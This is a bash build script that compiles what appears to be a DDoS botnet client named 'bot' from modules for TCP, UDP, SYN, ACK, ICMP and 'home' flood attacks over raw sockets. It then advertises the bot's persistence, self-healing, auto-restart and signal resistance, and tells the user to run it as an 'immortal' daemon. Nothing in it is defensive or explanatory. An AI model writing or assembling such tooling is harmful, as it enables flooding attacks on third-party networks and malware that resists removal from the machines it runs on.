#!/bin/bash
echo "[+] COMPILING ULTIMATE 24/7 BOT..."
gcc -o bot bot_main.c attack_parser.c \
    attacks/tcp_attack.c attacks/udp_attack.c attacks/syn_attack.c \
    attacks/ack_attack.c attacks/icmp_attack.c attacks/home_attack.c \
    network/raw_socket.c \
    -Wall -O2 -pthread -D_GNU_SOURCE

if [ -f "bot" ]; then
    chmod +x bot
    echo "[+] ULTIMATE BOT COMPILED!"
    echo "[+] Features:"
    echo "    - 24/7 CONNECTION - NEVER DIES"
    echo "    - SELF-HEALING - AUTO RESTART"  
    echo "    - MULTIPLE PERSISTENCE METHODS"
    echo "    - CONNECTION MONITORING"
    echo "    - SIGNAL RESISTANCE"
    echo ""
    echo "[+] Run: ./bot (immortal) or ./bot --no-daemon (debug)"
else
    echo "[-] COMPILATION FAILED!"
    exit 1
fi
